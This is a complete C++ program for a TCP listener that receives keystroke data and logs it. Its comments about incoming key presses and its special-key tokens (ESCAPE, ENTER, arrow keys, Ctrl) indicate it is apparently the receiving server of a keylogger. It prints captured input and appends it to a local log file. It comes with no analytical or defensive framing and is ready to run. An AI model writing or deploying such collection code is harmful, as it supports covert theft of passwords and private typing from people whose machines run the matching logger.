
#include <iostream>
#include <cstring>
#include <cstdlib>
#include <unistd.h>
#include <arpa/inet.h>
#include <fstream> 

using namespace std;

const int PORT = 12345; // Change this to your desired port

int main() {
    int server_fd, new_socket;
    struct sockaddr_in address;
    int opt = 1;
    int addrlen = sizeof(address);
    char buffer[65536] = {0};

    // Create socket file descriptor
    if ((server_fd = socket(AF_INET, SOCK_STREAM, 0)) == 0) {
        perror("Socket failed");
        exit(EXIT_FAILURE);
    }

    // Set socket options
    if (setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt))) {
        perror("setsockopt");
        exit(EXIT_FAILURE);
    }

    // Bind the socket to the port
    address.sin_family = AF_INET;
    address.sin_addr.s_addr = INADDR_ANY; // Listen on all interfaces
    address.sin_port = htons(PORT);

    if (bind(server_fd, (struct sockaddr*)&address, sizeof(address)) < 0) {
        perror("Bind failed");
        exit(EXIT_FAILURE);
    }

    // Start listening
    if (listen(server_fd, 3) < 0) {
        perror("Listen failed");
        exit(EXIT_FAILURE);
    }
    cout << "Listening on port " << PORT << "..." << endl;

    ofstream logFile("received_log.txt", ios::app);
    if (!logFile.is_open()) {
        cerr << "Failed to open log file!" << endl;
        exit(EXIT_FAILURE);
    }

    while (true) {
        // Accept an incoming connection
        if ((new_socket = accept(server_fd, (struct sockaddr*)&address, (socklen_t*)&addrlen)) < 0) {
            perror("Accept failed");
            exit(EXIT_FAILURE);
        }
        
        // Read data from the client
        int bytesRead = read(new_socket, buffer, sizeof(buffer) - 1);
        if (bytesRead > 0) {
            buffer[bytesRead] = '\0'; // Null-terminate the string
            // Process the incoming key presses
            string receivedData = buffer;


            // Check for specific key presses to determine output formatting
            if (receivedData == "[ESCAPE]" || receivedData == "[ENTER]" || receivedData == "[TAB]" ||
                receivedData == "[ALT]" || receivedData == "[CAPS]" || receivedData == "[RCtrl]" ||
                receivedData == "[LCtrl]" || receivedData == "[HOME]" || receivedData == "[LeftArrow]" ||
                receivedData == "[RightArrow]" || receivedData == "[UpArrow]" || receivedData == "[DownArrow]") {
                cout << receivedData << endl; 
                logFile << receivedData<< endl; 
                logFile.flush();
            } else {
                cout << receivedData; 
                logFile << receivedData; 
                logFile.flush();
            }
            cout.flush(); // Ensure the output is flushed immediately
        }

        // Send a response (optional)
        const char* response = "Message received.";
        send(new_socket, response, strlen(response), 0);
        close(new_socket); // Close the connection
    }

    logFile.close();

    return 0;
}
